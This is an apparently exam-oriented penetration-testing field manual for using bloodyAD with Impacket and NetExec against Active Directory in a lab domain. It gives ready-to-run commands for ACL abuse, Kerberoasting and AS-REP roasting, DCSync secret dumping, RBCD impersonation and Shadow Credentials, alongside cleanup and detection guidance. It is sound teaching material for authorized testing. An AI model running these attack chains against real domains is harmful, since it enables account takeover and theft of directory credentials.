# Active Directory Exploitation with bloodyAD
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ QREF_HUB]]

> [!TLDR]  
> A practical field manual for using `bloodyAD` to enumerate and manipulate Active Directory directly through LDAP/RPC. The workflow focuses on **enumeration → permission discovery → controlled modification → external verification → attack chaining → cleanup**.
> 
> **Core attack paths:**  
> `Enumeration → ACL Abuse → Credential/Account Manipulation → Kerberos Abuse → DCSync → RBCD → Shadow Credentials`
> 
> **Primary rule:** Never treat a successful LDAP modification as proof of exploitation. **Write → Verify → Exploit → Revert/Cleanup.**

---

## 🎯 Objective

Master direct Active Directory enumeration and object manipulation with `bloodyAD`, particularly when traditional Windows tooling such as PowerShell, PowerView, or other endpoint-resident utilities are restricted or monitored.

The goal is not simply to memorize `bloodyAD` syntax, but to understand how LDAP object attributes, ACLs, Kerberos, delegation, and directory replication permissions can be chained into practical privilege-escalation paths.

---

## 📋 Overview

`bloodyAD` is a Python-based Active Directory exploitation and administration tool that communicates directly with AD services such as LDAP and RPC.

It is particularly useful from a Linux attack host because many operations can be performed without executing PowerShell tooling on the target.

### Core Capabilities

|Capability|Purpose|
|---|---|
|LDAP Enumeration|Query users, groups, computers, OUs, DNS and object attributes|
|Object Modification|Modify AD attributes directly|
|UAC Manipulation|Enable/disable specific account-control flags|
|Password Operations|Change passwords where permissions allow|
|ACL Abuse|Abuse permissions such as `GenericAll` and `ForceChangePassword`|
|Kerberos Abuse|Modify SPNs and pre-authentication settings|
|DCSync|Grant and abuse directory replication rights|
|RBCD|Configure resource-based constrained delegation|
|Shadow Credentials|Manipulate `msDS-KeyCredentialLink`|
|Computer Accounts|Create and manipulate machine objects|
|LAPS Enumeration|Query exposed local administrator password attributes|

---

## 🧠 Core Mental Model

Think of `bloodyAD` as an **LDAP/RPC manipulation layer**.

```text
             Active Directory
                    │
        ┌───────────┴───────────┐
        │                       │
      LDAP                     RPC
        │                       │
        └───────────┬───────────┘
                    │
                bloodyAD
                    │
       ┌────────────┼────────────┐
       │            │            │
    Enumerate     Modify       Abuse
       │            │            │
    Users        Attributes     ACLs
    Groups       UAC            DCSync
    Computers    SPNs           RBCD
    OUs          Passwords      Shadow Creds
    DNS          Delegation
```

The important distinction is:

```text
Enumeration
    ↓
Find an interesting object
    ↓
Determine your effective permission
    ↓
Modify the object/ACL
    ↓
Verify the modification
    ↓
Use another tool to exploit the result
    ↓
Validate privilege
    ↓
Cleanup
```

---

# 🔧 Prerequisites & Authentication

Before beginning an attack path, establish:

- Domain name
    
- Domain Controller IP
    
- Valid credentials or authentication material
    
- DNS resolution
    
- LDAP connectivity
    
- Kerberos connectivity where required
    
- Current user privileges
    
- Target object
    
- Required permission for the intended modification
    

### Basic Variables

```bash
export DOMAIN='ignite.local'
export DC_IP='192.168.1.11'
export USER='administrator'
export PASS='Ignite@987'
```

> [!WARNING]  
> Avoid placing real engagement credentials directly into shell history when possible. Prefer an appropriate credential mechanism or environment variable during an authorized engagement.

### Basic Connectivity

```bash
ping -c 1 $DC_IP
```

```bash
nxc ldap $DC_IP -u "$USER" -p "$PASS"
```

```bash
nxc smb $DC_IP -u "$USER" -p "$PASS"
```

> [!INFO]  
> If LDAP authentication works but later operations fail, do not immediately assume the password is wrong. The failure may be caused by insufficient object permissions, LDAP signing/channel requirements, Kerberos configuration, or an incorrect distinguished name.

---

# 🗺️ Phase 1: Architecture & DNS Mapping

## 1.1 Enumerate Containers

> [!INFO]  
> **Purpose:** Identify the organizational structure of the domain before targeting individual accounts or computers.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get children --otype container
```

### Look For

- `CN=Users`
    
- `CN=Computers`
    
- Security-related containers
    
- Custom OUs
    
- Administrative OUs
    
- Service-specific OUs
    
- Unusual nested structures
    

```text
Domain
├── Users
├── Computers
├── Domain Controllers
├── Servers
├── Workstations
├── Service Accounts
└── Administrative OUs
```

> [!TIP]  
> Custom OUs are often more interesting than the default containers because they may reveal organizational roles, server tiers, application infrastructure, or administrative boundaries.

---

## 1.2 Enumerate User Objects

> [!INFO]  
> **Purpose:** Establish the account population before hunting for privileged, service, disabled, or unusual accounts.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get children --otype useronly
```

Record:

```text
Username
Description
Group Membership
SPNs
UAC Flags
Password-related attributes
Administrative indicators
```

---

## 1.3 DNS Enumeration

> [!INFO]  
> **Purpose:** Enumerate internal DNS information that can reveal servers, applications, alternate names, and infrastructure that may not be obvious from the initial network scan.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get dnsDump
```

### Investigate

```text
DCs
File Servers
SQL Servers
Web Servers
Exchange
Backup Infrastructure
Management Systems
Certificate Services
Legacy Hosts
```

> [!SUCCESS]  
> DNS enumeration should feed back into your host-enumeration phase. Every discovered hostname is another candidate for SMB, LDAP, Kerberos, WinRM, MSSQL, HTTP, or other service enumeration.

---

# 👥 Phase 2: Privilege & Membership Analysis

## 2.1 Enumerate User Membership

> [!TIP]  
> **Purpose:** Determine which security groups directly or indirectly influence the privileges of a target account.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get membership raj
```

### Investigate

```text
Domain Admins
Enterprise Admins
Administrators
Account Operators
Backup Operators
Server Operators
DNSAdmins
Remote Management groups
Application-specific groups
Custom privileged groups
```

---

## 2.2 Enumerate High-Value Group Members

> [!TIP]  
> **Purpose:** Identify the accounts currently holding membership in highly privileged groups.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get object "Domain Admins" --attr member
```

> [!WARNING]  
> Do not assume that membership in a group is the only privilege path. An account may have no obvious privileged membership while still possessing dangerous ACLs over a privileged object.

---

## 2.3 Inspect a User Object

> [!INFO]  
> **Purpose:** Examine the complete LDAP representation of an account.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get object aaru
```

### Interesting Attributes

```text
sAMAccountName
memberOf
description
servicePrincipalName
userAccountControl
pwdLastSet
adminCount
objectSid
objectGUID
msDS-KeyCredentialLink
```

> [!CHECK]  
> When reviewing an object, do not only look at the obvious attributes. The attack path may be hidden inside an attribute that controls authentication, delegation, or authorization.

---

# ⚙️ Phase 3: Account Management Attacks

## 3.1 Disable an Account

> [!WARNING]  
> **Purpose:** Demonstrates the ability to modify account-control flags. In a real engagement, account disabling should only be performed when explicitly authorized because it can cause availability impact.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
add uac tom -f ACCOUNTDISABLE
```

### Verify

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get object tom --attr userAccountControl
```

---

## 3.2 Re-enable an Account

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
remove uac tom -f ACCOUNTDISABLE
```

### Verify

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get object tom --attr userAccountControl
```

> [!SUCCESS]  
> Treat UAC modification as a reversible state change:

```text
Record original state
        ↓
Modify UAC
        ↓
Verify
        ↓
Perform authorized test
        ↓
Restore original state
```

---

## 3.3 Machine Account Quota

> [!TIP]  
> **Purpose:** Determine whether authenticated users can create computer accounts. This is an important prerequisite when evaluating RBCD attack paths.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get object "DC=$([echo $DOMAIN | sed 's/\./,DC=/g'])" \
--attr ms-DS-MachineAccountQuota
```

Or directly:

```bash
bloodyAD --host 192.168.1.11 -d ignite.local \
-u administrator -p 'Ignite@987' \
get object "DC=ignite,DC=local" \
--attr ms-DS-MachineAccountQuota
```

### Interpretation

```text
MAQ > 0
    ↓
Potential ability to create machine accounts
    ↓
Investigate RBCD

MAQ = 0
    ↓
Default machine-account creation path is restricted
    ↓
Look for alternative computer-object permissions
```

> [!ABSTRACT]  
> **MAQ does not equal RBCD by itself.**  
> MAQ gives a possible way to obtain a computer account. RBCD additionally requires the ability to modify the target computer's delegation configuration.

---

# 🏹 Phase 4: Kerberos-Based Attacks

## 4.1 SPN Modification

> [!DANGER]  
> **Purpose:** Demonstrate the impact of permissions that allow modification of `servicePrincipalName`.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
set object raj servicePrincipalName \
-v 'ignite/hackingarticles'
```

### Verify

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get object raj --attr servicePrincipalName
```

### Attack Concept

```text
Write SPN
   ↓
Account becomes associated with a service
   ↓
Request Kerberos service ticket
   ↓
Ticket may become crackable
   ↓
Offline password analysis
```

> [!WARNING]  
> SPN modification alone does not provide the password. It creates the Kerberos condition that can make the account roastable.

---

## 4.2 Hunt for Kerberoastable Accounts

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get search \
--filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' \
--attr sAMAccountName,servicePrincipalName
```

### Investigate

```text
Service Account
        ↓
SPN
        ↓
Ticket Request
        ↓
Offline Password Cracking
        ↓
Credential Reuse
```

---

## 4.3 AS-REP Roasting

> [!DANGER]  
> **Purpose:** Demonstrate the risk of accounts configured without Kerberos pre-authentication.

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
add uac yashika -f DONT_REQ_PREAUTH
```

### Verify

```bash
bloodyAD --host $DC_IP -d $DOMAIN -u "$USER" -p "$PASS" \
get object yashika --attr userAccountControl
```

### Request AS-REP Material

```bash
impacket-GetNPUsers ignite.local/yashika \
-dc-ip 192.168.1.11 \
-no-pass
```

> [!ABSTRACT]  
> **Kerberoasting:** service ticket associated with an SPN.  
> **AS-REP roasting:** authentication response exposed because pre-authentication is not required.

Do not confuse the two attack paths.

---

# 🔨 Phase 5: User & Credential Manipulation

## 5.1 Create a User

> [!INFO]  
> **Purpose:** Demonstrate the ability to create directory objects when the authenticated principal possesses the necessary permissions.

```bash
bloodyAD -d ignite.local \
-u administrator -p 'Ignite@987' \
--host 192.168.1.11 \
add user kinjal Password@1
```

---

## 5.2 Verify the User

```bash
bloodyAD --host 192.168.1.11 \
-d ignite.local \
-u administrator -p 'Ignite@987' \
get object kinjal
```

### Minimum Validation

```text
Object exists
Account enabled
Expected DN
Expected username
Expected group membership
Expected password state
```

---

## 5.3 LAPS Enumeration

> [!TIP]  
> **Purpose:** Identify computers exposing LAPS-managed local administrator credentials through readable directory attributes.

```bash
bloodyAD --host 192.168.1.11 \
-d ignite.local \
-u aarti -p 'Password@1' \
get search \
--filter '(ms-mcs-admpwdexpirationtime=*)' \
--attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

### Attack Path

```text
LDAP Read Permission
        ↓
LAPS Attribute
        ↓
Local Administrator Credential
        ↓
Authenticate to Target Computer
        ↓
Local Privilege
        ↓
Further Enumeration
```

> [!WARNING]  
> Modern Windows environments may use Windows LAPS attributes rather than legacy `ms-MCS-*` attributes. Always determine which LAPS implementation the environment uses before assuming a particular attribute exists.

---

## 5.4 Search for Passwords in Descriptions

> [!TIP]  
> Poor credential hygiene can expose passwords through ordinary LDAP attributes.

```bash
bloodyAD -u raj -p 'Password@1' \
-d ignite.local \
--host 192.168.1.48 \
get search \
--filter '(|(userPassword=*)(description=*))' \
--attr sAMAccountName,userPassword,description
```

### Review

```text
description
info
comment
userPassword
service-specific attributes
```

> [!WARNING]  
> A description containing a password is a credential exposure issue, not a legitimate password-management mechanism.

---

# 🔑 Phase 6: DCSync Attack Path

## 6.1 Understand the Required Rights

DCSync abuse relies on directory replication permissions.

The important permissions include:

```text
DS-Replication-Get-Changes
DS-Replication-Get-Changes-All
```

Depending on the operation and environment, additional replication-related rights may be relevant.

The key concept:

```text
Normal User
    ↓
Replication Rights
    ↓
Acts like a replication partner
    ↓
Directory secrets can be requested
```

---

## 6.2 Grant Replication Rights

> [!DANGER]  
> **Purpose:** Demonstrate the impact of excessive directory replication privileges.

```bash
bloodyAD -d ignite.local \
-u administrator -p 'Ignite@987' \
--host 192.168.1.11 \
add dcsync kinjal
```

---

## 6.3 Verify the Modification

```bash
bloodyAD -d ignite.local \
-u administrator -p 'Ignite@987' \
--host 192.168.1.11 \
get object kinjal
```

> [!CHECK]  
> Always verify that the expected ACL/replication permissions were actually applied before moving to the exploitation stage.

---

## 6.4 Execute DCSync

```bash
impacket-secretsdump \
ignite.local/kinjal:'Password@1'@192.168.1.11
```

### Expected Concept

```text
Controlled Account
       ↓
Replication Rights
       ↓
DCSync Request
       ↓
NTLM / Kerberos Secrets
       ↓
Credential Validation
       ↓
Privilege Expansion
```

> [!DANGER]  
> DCSync is a high-impact operation. In production engagements, obtain explicit authorization and scope confirmation before requesting directory secrets.

---

## 6.5 Revoke Replication Rights

> [!SUCCESS]  
> Cleanup is part of the attack, not an optional final step.

```bash
bloodyAD -d ignite.local \
-u administrator -p 'Ignite@987' \
--host 192.168.1.11 \
remove dcsync kinjal
```

### Verify Cleanup

```bash
bloodyAD -d ignite.local \
-u administrator -p 'Ignite@987' \
--host 192.168.1.11 \
get object kinjal
```

---

# 🎭 Phase 7: Active Directory ACL Abuse

## 7.1 ForceChangePassword

> [!DANGER]  
> **Concept:** If an account has the appropriate `ForceChangePassword` relationship over another account, it may be possible to reset that user's password without knowing the original password.

```bash
bloodyAD -d ignite.local \
-u natasha -p 'Password@1' \
--host 192.168.1.11 \
set password hulk Ironman@123
```

### Verify

```bash
nxc ldap 192.168.1.11 \
-u hulk \
-p 'Ironman@123'
```

### Attack Chain

```text
ACL Enumeration
      ↓
ForceChangePassword
      ↓
Reset Target Password
      ↓
Authenticate as Target
      ↓
Enumerate New Privileges
```

> [!WARNING]  
> Password-reset abuse can immediately affect a legitimate user's access. Use only within the authorized scope.

---

# 7.2 GenericAll

> [!DANGER]  
> `GenericAll` effectively provides broad control over an AD object. The practical impact depends on the object type.

Example:

```bash
bloodyAD --host 192.168.1.11 \
-d ignite.local \
-u administrator -p 'Ignite@987' \
add genericAll \
"CN=Domain Admins,CN=Users,DC=ignite,DC=local" \
aaru
```

### Why Object Type Matters

```text
GenericAll → User
    ↓
Potential password / attribute manipulation

GenericAll → Group
    ↓
Potential membership manipulation

GenericAll → Computer
    ↓
Potential computer-object manipulation

GenericAll → Domain
    ↓
Potentially catastrophic control
```

---

## 7.3 Abuse Group Control

```bash
bloodyAD --host 192.168.1.11 \
-d ignite.local \
-u aaru -p 'Password@1' \
add groupMember "Domain Admins" "aaru"
```

### Verify

```bash
bloodyAD --host 192.168.1.11 \
-d ignite.local \
-u aaru -p 'Password@1' \
get membership aaru
```

> [!SUCCESS]  
> The important lesson is not the specific `Domain Admins` example. The methodology is:

```text
Find ACL
   ↓
Identify controlled object
   ↓
Understand effective permission
   ↓
Determine abuse primitive
   ↓
Modify object
   ↓
Verify privilege
```

---

# 🔀 Phase 8: Resource-Based Constrained Delegation

## 8.1 RBCD Prerequisites

Before attempting RBCD, establish:

```text
1. Can I create a computer account?
2. Can I modify the target computer's delegation attribute?
3. Do I control the created computer account?
4. Can Kerberos communication with the DC succeed?
5. Is the target service/SPN valid?
```

The attack is conceptually:

```text
User
 ↓
Create Computer Account
 ↓
Control Computer Account
 ↓
Modify Target's RBCD Attribute
 ↓
Request S4U Ticket
 ↓
Impersonate Privileged User
 ↓
Access Target Service
```

---

## 8.2 Create Computer Account

> [!DANGER]  
> Requires the necessary computer-object creation privileges, commonly influenced by Machine Account Quota.

```bash
bloodyAD -u geet \
-p 'Password@1' \
-d ignite.local \
--host 192.168.1.11 \
add computer fakecomp 'Password@123'
```

### Verify

```bash
bloodyAD -u geet \
-p 'Password@1' \
-d ignite.local \
--host 192.168.1.11 \
get object fakecomp$
```

---

## 8.3 Configure RBCD

> [!DANGER]  
> RBCD is controlled through the target computer's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute.

```bash
bloodyAD --host 192.168.1.11 \
-u geet -p 'Password@1' \
-d ignite.local \
add rbcd 'DC$' 'fakecomp$'
```

### Verify

```bash
bloodyAD --host 192.168.1.11 \
-u geet -p 'Password@1' \
-d ignite.local \
get object 'DC$'
```

> [!CHECK]  
> The important verification point is whether the controlled computer account has actually been granted the ability to act on behalf of users to the target service.

---

## 8.4 Request S4U Service Ticket

```bash
impacket-getST \
ignite.local/'fakepc$':Password@123 \
-spn cifs/DC.ignite.local \
-impersonate administrator \
-dc-ip 192.168.1.11
```

### Attack Flow

```text
fakecomp$
    │
    ├── Controlled by attacker
    │
    ▼
RBCD on DC$
    │
    ▼
S4U2Self / S4U2Proxy
    │
    ▼
Administrator Service Ticket
    │
    ▼
CIFS on DC
```

---

## 8.5 Use the Kerberos Ticket

```bash
export KRB5CCNAME=administrator@cifs_dc.ignite.local@IGNITE.LOCAL.ccache
```

```bash
impacket-psexec \
ignite.local/administrator@DC.ignite.local \
-k -no-pass \
-dc-ip 192.168.1.11
```

> [!WARNING]  
> Kerberos is sensitive to DNS, SPNs, clock synchronization, realm configuration, and hostname resolution. A failed S4U operation does not necessarily mean the RBCD configuration itself failed.

---

# 👤 Phase 9: Shadow Credentials

## 9.1 Understand Shadow Credentials

Shadow Credentials abuse the `msDS-KeyCredentialLink` attribute.

Conceptually:

```text
Controlled Account
       ↓
Write KeyCredentialLink
       ↓
Target now has attacker-controlled key material
       ↓
PKINIT authentication
       ↓
Obtain Kerberos credentials
       ↓
Authenticate as target
```

---

## 9.2 Add Shadow Credentials

> [!DANGER]  
> This operation modifies a sensitive authentication attribute and should only be performed against an explicitly authorized target.

```bash
bloodyAD --host 192.168.1.11 \
-u sita -p 'Password@1' \
-d ignite.local \
add shadowCredentials DC$
```

### Follow-Up

Depending on the environment and tooling:

```text
PKINIT
   ↓
Certificate / Key Material
   ↓
TGT
   ↓
Kerberos Authentication
```

Potential tooling includes:

```text
impacket-getTGT
Certipy
Whisker
```

> [!CHECK]  
> Confirm that the target supports the required PKINIT infrastructure before assuming that Shadow Credentials will produce a usable authentication path.

---

# 🧩 Phase 10: Attack-Path Correlation

The real value of `bloodyAD` appears when individual primitives are chained together.

## Path A — ACL → Password Reset

```text
Enumerate ACL
    ↓
ForceChangePassword
    ↓
Reset Password
    ↓
nxc ldap
    ↓
New Account Access
    ↓
Re-enumerate
```

---

## Path B — MAQ → RBCD

```text
Check MAQ
    ↓
Create Computer
    ↓
Control Computer Account
    ↓
Write RBCD
    ↓
Request S4U Ticket
    ↓
Impersonate Target
    ↓
Service Access
```

---

## Path C — ACL → DCSync

```text
Identify Writable ACL
    ↓
Grant Replication Rights
    ↓
Verify ACL
    ↓
secretsdump
    ↓
Credential Material
    ↓
Validate High-Privilege Access
    ↓
Revoke Rights
```

---

## Path D — SPN → Kerberoasting

```text
Identify Writable User
    ↓
Write SPN
    ↓
Verify SPN
    ↓
Request Service Ticket
    ↓
Offline Password Analysis
    ↓
Validate Credentials
```

---

## Path E — Shadow Credentials

```text
Identify Target
    ↓
Determine Write Access
    ↓
Modify msDS-KeyCredentialLink
    ↓
PKINIT
    ↓
TGT
    ↓
Kerberos Authentication
```

---

# 🔍 Phase 11: Verification Methodology

> [!TLDR]  
> **Never stop at "command returned successfully."**

For every modification:

```text
WRITE
  ↓
READ BACK
  ↓
VERIFY
  ↓
EXPLOIT
  ↓
VERIFY PRIVILEGE
  ↓
CLEANUP
  ↓
READ BACK AGAIN
```

### Example

```bash
# Modify
bloodyAD ... add dcsync kinjal

# Verify
bloodyAD ... get object kinjal

# Exploit
impacket-secretsdump ...

# Cleanup
bloodyAD ... remove dcsync kinjal

# Verify cleanup
bloodyAD ... get object kinjal
```

---

# 🧪 Phase 12: Troubleshooting

## Authentication Failure

Check:

```text
Username
Password
Domain
DC IP
DNS
LDAP connectivity
Account status
```

Validate:

```bash
nxc ldap $DC_IP -u "$USER" -p "$PASS"
```

---

## Kerberos Failure

Check:

```text
DNS resolution
FQDN
SPN
System time
Kerberos realm
/etc/krb5.conf
ccache path
```

Test:

```bash
nslookup dc.ignite.local
```

```bash
timedatectl
```

---

## LDAP Modification Denied

If an operation returns an access-denied condition:

```text
Authenticated?
      ↓
Correct target?
      ↓
Correct DN?
      ↓
Do I actually have the required ACL?
      ↓
Is the object protected?
      ↓
Is inheritance blocked?
      ↓
Is the required permission indirect?
```

> [!WARNING]  
> Do not interpret authentication as authorization. Being able to bind to LDAP does not mean the account can modify arbitrary objects.

---

## RBCD Failure

Check:

```text
Computer account exists
        ↓
Computer password is correct
        ↓
Target computer exists
        ↓
RBCD attribute was modified
        ↓
SPN is correct
        ↓
DNS resolves target
        ↓
Kerberos works
        ↓
Requested service exists
```

---

## Shadow Credential Failure

Check:

```text
Target accepts modification
        ↓
msDS-KeyCredentialLink changed
        ↓
PKINIT available
        ↓
Certificate/key material valid
        ↓
KDC reachable
        ↓
DNS/time correct
```

---

# 🧹 Phase 13: Cleanup & State Restoration

> [!SUCCESS]  
> A professional penetration test does not end when administrative access is obtained. Every temporary modification should have a documented rollback procedure.

## Cleanup Checklist

-  Remove temporary users
    
-  Remove temporary computer accounts
    
-  Remove temporary group memberships
    
-  Revoke DCSync permissions
    
-  Remove temporary SPNs
    
-  Restore UAC flags
    
-  Remove RBCD configuration
    
-  Remove Shadow Credentials
    
-  Restore modified passwords where authorized
    
-  Record objects that could not be restored
    
-  Validate final state
    

---

## State Tracking

Maintain a simple change log:

```text
Object:
Modification:
Original State:
New State:
Timestamp:
Operator:
Verification:
Cleanup Command:
Cleanup Verified:
```

> [!ABSTRACT]  
> This turns exploitation into a reproducible engagement workflow rather than a collection of disconnected commands.

---

# 🧠 Exam Mental Model

## The `bloodyAD` Decision Tree

```text
START
  │
  ▼
Can I authenticate?
  │
  ├── NO → Fix credentials / DNS / connectivity
  │
  └── YES
       │
       ▼
Enumerate Domain
       │
       ├── Users
       ├── Groups
       ├── Computers
       ├── OUs
       ├── DNS
       └── Attributes
       │
       ▼
Find Interesting Object
       │
       ▼
What can I modify?
       │
       ├── Password
       │      └── ForceChangePassword
       │
       ├── Group
       │      └── GenericAll / Membership Abuse
       │
       ├── User
       │      ├── SPN
       │      ├── UAC
       │      └── Shadow Credentials
       │
       ├── Domain
       │      └── Replication Rights
       │
       └── Computer
              └── RBCD
       │
       ▼
VERIFY
       │
       ▼
CHAIN
       │
       ▼
VALIDATE ACCESS
       │
       ▼
CLEANUP
```

---

# ⚡ Quick Reference

## Enumeration

```bash
# Containers
bloodyAD ... get children --otype container

# Users
bloodyAD ... get children --otype useronly

# Membership
bloodyAD ... get membership USER

# Object
bloodyAD ... get object OBJECT

# DNS
bloodyAD ... get dnsDump

# Object attributes
bloodyAD ... get object OBJECT --attr ATTRIBUTE
```

---

## Account Manipulation

```bash
# Disable
bloodyAD ... add uac USER -f ACCOUNTDISABLE

# Enable
bloodyAD ... remove uac USER -f ACCOUNTDISABLE

# Create user
bloodyAD ... add user USER PASSWORD

# Change password
bloodyAD ... set password USER PASSWORD
```

---

## Kerberos

```bash
# Add SPN
bloodyAD ... set object USER servicePrincipalName -v 'service/name'

# AS-REP condition
bloodyAD ... add uac USER -f DONT_REQ_PREAUTH

# Request AS-REP
impacket-GetNPUsers DOMAIN/USER -dc-ip DC_IP -no-pass
```

---

## DCSync

```bash
# Grant
bloodyAD ... add dcsync USER

# Dump
impacket-secretsdump DOMAIN/USER:PASSWORD@DC_IP

# Revoke
bloodyAD ... remove dcsync USER
```

---

## ACL Abuse

```bash
# GenericAll
bloodyAD ... add genericAll TARGET PRINCIPAL

# Group membership
bloodyAD ... add groupMember "GROUP" "USER"

# Verify
bloodyAD ... get membership USER
```

---

## RBCD

```bash
# Create computer
bloodyAD ... add computer COMPUTER PASSWORD

# Configure RBCD
bloodyAD ... add rbcd TARGET$ COMPUTER$

# Request ticket
impacket-getST DOMAIN/COMPUTER$:PASSWORD \
-spn SERVICE/TARGET \
-impersonate USER \
-dc-ip DC_IP
```

---

## Shadow Credentials

```bash
bloodyAD ... add shadowCredentials TARGET$
```

Then continue with an appropriate PKINIT-capable workflow.

---

# 🛡️ Defensive Perspective

|Attack / Weakness|Directory Indicator|Detection|Mitigation|
|---|---|---|---|
|GenericAll|Broad object ACL|ACL/security descriptor changes|Apply least privilege and regularly review privileged ACLs|
|ForceChangePassword|Extended right on target|Password reset activity|Remove unnecessary delegated password-reset rights|
|SPN Abuse|`servicePrincipalName` modification|Directory modification events|Restrict SPN write permissions|
|AS-REP Roasting|`DONT_REQ_PREAUTH`|UAC modification|Require Kerberos pre-authentication|
|DCSync|Replication permissions|Event ID 4662 / unusual replication activity|Restrict replication rights to authorized principals|
|RBCD|`msDS-AllowedToActOnBehalfOfOtherIdentity`|Event ID 5136|Restrict computer-object modification|
|Shadow Credentials|`msDS-KeyCredentialLink`|Event ID 5136|Monitor changes to authentication attributes|
|LAPS Exposure|LAPS password attributes|Unusual LDAP queries|Restrict LAPS read permissions|
|Rogue Computer|New computer objects|Directory object creation|Reduce MAQ and monitor machine-account creation|
|Group Abuse|Group membership/ACL change|Security group change events|Protect privileged groups and use tiered administration|

> [!INFO]  
> Event IDs are useful starting points, but detection should correlate **who made the change, source host, target object, previous value, new value, and surrounding authentication activity** rather than relying on a single event.

---

# 🎯 High-Value Attributes to Remember

|Attribute|Why It Matters|
|---|---|
|`userAccountControl`|Account security flags|
|`servicePrincipalName`|Kerberos service identity / roasting|
|`ms-DS-MachineAccountQuota`|Computer-account creation capability|
|`msDS-AllowedToActOnBehalfOfOtherIdentity`|RBCD configuration|
|`msDS-KeyCredentialLink`|Shadow Credentials / PKINIT|
|`ms-MCS-AdmPwd`|Legacy LAPS password|
|`ms-MCS-AdmPwdExpirationTime`|Legacy LAPS expiration|
|`member`|Group membership|
|`memberOf`|Group relationships|
|`adminCount`|Protected/high-privilege account indicator|
|`objectSid`|Security principal identity|
|`objectGUID`|Object identity|
|`pwdLastSet`|Password-change information|
|`description`|Potential accidental information disclosure|

---

# 🧩 Tool Interoperability

`bloodyAD` is rarely the only tool required.

Think of the toolkit as separate layers:

```text
                    AD Attack Chain
                          │
        ┌─────────────────┼─────────────────┐
        │                 │                 │
     Discovery         Modification      Exploitation
        │                 │                 │
     NetExec           bloodyAD          Impacket
     Nmap              LDAP              Kerberos
     BloodHound         ACL              SMB
        │                 │                 │
        └─────────────────┼─────────────────┘
                          │
                       Verify
                          │
                     Re-enumerate
```

### Typical Division of Labor

|Tool|Primary Role|
|---|---|
|`nxc`|Authentication, enumeration and validation|
|`bloodyAD`|LDAP/RPC object manipulation|
|`impacket`|Kerberos, SMB, DCSync and ticket operations|
|BloodHound|Relationship and ACL attack-path visualization|
|`ldapsearch`|Raw LDAP querying|
|`certipy`|AD CS enumeration and exploitation|
|`Rubeus`|Windows-side Kerberos operations|

---

# 🧪 Practice Checklist

## Enumeration

-  Enumerate domain containers
    
-  Enumerate users
    
-  Enumerate privileged groups
    
-  Inspect target user attributes
    
-  Dump internal DNS information
    
-  Identify interesting computers
    
-  Check `adminCount`
    
-  Check SPNs
    
-  Check `userAccountControl`
    
-  Check MAQ
    

## Account Abuse

-  Create a test user
    
-  Verify the created object
    
-  Disable a test account
    
-  Restore the account
    
-  Identify password-reset permissions
    
-  Perform a controlled password reset
    
-  Verify authentication
    

## Kerberos

-  Identify SPNs
    
-  Understand Kerberoasting
    
-  Configure a lab SPN
    
-  Verify SPN modification
    
-  Understand AS-REP roasting
    
-  Configure a lab account without pre-auth
    
-  Request AS-REP material
    
-  Restore the original UAC configuration
    

## DCSync

-  Identify replication permissions
    
-  Grant DCSync rights in a lab
    
-  Verify the ACL
    
-  Perform a controlled DCSync
    
-  Validate recovered credential material
    
-  Remove replication rights
    
-  Verify cleanup
    

## ACL Abuse

-  Identify `GenericAll`
    
-  Identify `ForceChangePassword`
    
-  Determine target object type
    
-  Map permission → abuse primitive
    
-  Execute controlled modification
    
-  Validate resulting access
    
-  Restore original state
    

## RBCD

-  Check MAQ
    
-  Create a computer account
    
-  Verify computer object
    
-  Configure RBCD
    
-  Verify RBCD
    
-  Request S4U ticket
    
-  Use Kerberos authentication
    
-  Remove RBCD configuration
    
-  Remove temporary computer account
    

## Shadow Credentials

-  Identify writable target
    
-  Understand `msDS-KeyCredentialLink`
    
-  Add test Shadow Credential
    
-  Verify attribute modification
    
-  Perform PKINIT authentication
    
-  Remove injected credential
    
-  Verify cleanup
    

---

# 📝 Reporting Notes

When documenting a `bloodyAD` attack, capture **five things**:

### 1. Initial Access / Position

```text
Account:
Domain:
Privileges:
Source Host:
```

### 2. Vulnerable Relationship

```text
Attacker Principal:
Target Object:
Permission / Attribute:
Why It Matters:
```

### 3. Modification

```text
Command:
Object Modified:
Attribute:
Original State:
Modified State:
```

### 4. Impact

```text
Authentication gained:
Privilege obtained:
Sensitive access demonstrated:
Attack path:
```

### 5. Remediation

```text
Remove excessive ACL
Restrict replication rights
Reduce MAQ
Protect privileged groups
Restrict LAPS access
Monitor sensitive attribute changes
Implement tiered administration
```

> [!SUCCESS]  
> This produces a much stronger penetration-test finding than simply reporting that "`bloodyAD` was used."

---

# 🧠 Final Exam Memory Map

```text
                    BLOODYAD
                       │
        ┌──────────────┼──────────────┐
        │              │              │
     ENUMERATE       MODIFY         ABUSE
        │              │              │
        ▼              ▼              ▼
    Users/Groups     UAC           Password
    Computers        SPN           GenericAll
    OUs               ACL           DCSync
    DNS               RBCD          RBCD
    Attributes        Shadow        Shadow Creds
        │              │              │
        └──────────────┼──────────────┘
                       ▼
                    VERIFY
                       │
                       ▼
                     CHAIN
                       │
                       ▼
                  PRIVILEGE
                       │
                       ▼
                    CLEANUP
```

> [!ABSTRACT]
> 
